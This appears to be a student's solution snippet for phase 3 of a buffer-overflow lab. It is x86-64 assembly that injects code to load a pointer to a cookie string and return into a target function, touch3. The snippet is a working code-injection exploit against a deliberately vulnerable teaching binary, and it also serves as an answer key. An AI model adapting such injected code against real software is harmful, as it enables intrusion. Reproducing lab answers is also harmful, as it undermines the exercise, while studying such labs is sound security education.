# Phase 3 injected code
# String "59b997fa" will be placed at buffer+48 (after return address) = 0x5561dc88 + 48 = 0x5561dcb8
movq $0x5561dcb8, %rdi   # Pointer to cookie string  
movq $0x555555555c19, %rax  # Load touch3 address into rax
pushq %rax               # Push touch3 address
ret                      # Return to touch3
